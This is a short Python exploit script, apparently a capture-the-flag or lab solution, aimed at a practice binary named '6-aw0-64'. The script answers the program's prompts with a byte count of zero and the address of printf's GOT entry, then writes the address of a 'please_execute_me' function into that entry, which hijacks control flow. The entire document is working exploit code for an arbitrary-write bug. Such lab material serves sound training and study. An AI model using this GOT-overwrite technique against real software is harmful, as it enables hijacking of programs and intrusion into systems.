#!/usr/bin/env python3
from util import *

path = './6-aw0-64'

p = P(path)
e = ELF(path)

p.sendlineafter(b'How many bytes do you want to write', b'0')
p.sendlineafter(b'What is the address that you want to write', hex(e.got['printf']).encode())
p.sendlineafter(b'Please provide your input', p64(e.symbols['please_execute_me']))

p.normal()
